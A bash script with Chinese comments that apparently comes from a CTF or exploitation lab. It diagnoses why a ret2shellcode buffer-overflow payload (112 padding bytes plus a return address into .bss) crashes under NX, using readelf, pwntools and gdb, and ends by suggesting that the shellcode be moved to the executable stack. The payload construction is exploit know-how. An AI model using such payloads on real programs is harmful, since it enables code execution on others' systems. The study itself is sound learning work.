#!/bin/bash
# ret2shellcode 根因分析：新内核 NX 生效 -> .bss 不可执行，原 payload 跳 0x804a080 崩溃
set -u
ROOT="$(cd "$(dirname "$0")/.." && pwd)"  # 仓库内相对定位
BIN="$ROOT/src/bin"
cd "$BIN" || exit 1

echo "===== 1) ret2shellcode 段权限：.bss(0x804a080) 位于 RW 段，无 X 权限 ====="
echo "\$ readelf -lW ret2shellcode"
readelf -lW ret2shellcode
echo
echo "\$ readelf -SW ret2shellcode | grep -E '.text|.bss|.data'"
readelf -SW ret2shellcode | grep -E '\.text|\.bss|\.data'
echo
echo "===== 2) 按原题思路构造 payload 并运行（跳 buf2=0x804a080） ====="
python3 - <<'PY'
from pwn import *
context.log_level = 'error'
open('/tmp/sc_bss_payload', 'wb').write(b'A'*112 + p32(0x804a080) + b'\n')
print('payload = 112*"A" + p32(0x804a080)，写入 /tmp/sc_bss_payload')
PY
echo
echo "\$ gdb -q -batch -ex 'run < /tmp/sc_bss_payload' -ex 'info proc mappings' ./ret2shellcode"
gdb -q -batch \
  -ex 'set pagination off' -ex 'set confirm off' \
  -ex 'run < /tmp/sc_bss_payload' \
  -ex 'printf "SIGSEGV 后 EIP=%#x ESP=%#x\n", $eip, $esp' \
  -ex 'x/i $eip' \
  -ex 'info proc mappings' \
  ./ret2shellcode 2>&1
echo
echo "===== 3) 结论 ====="
echo "返回地址覆盖成功：EIP=0x804a080 正是 buf2 地址，但该页在 mappings 里是 rw-p（不可执行），"
echo "内核 NX 拒绝执行，因此原题“把 shellcode 放进 .bss 的 buf2 再跳过去”在新环境失效。"
echo "注意 mappings 中 [stack] 权限为 rwxp —— 本题 ELF 的 GNU_STACK 是 RWE，栈可执行，"
echo "故等价复现改为把 shellcode 放在 gets 的栈缓冲区并跳回栈。"
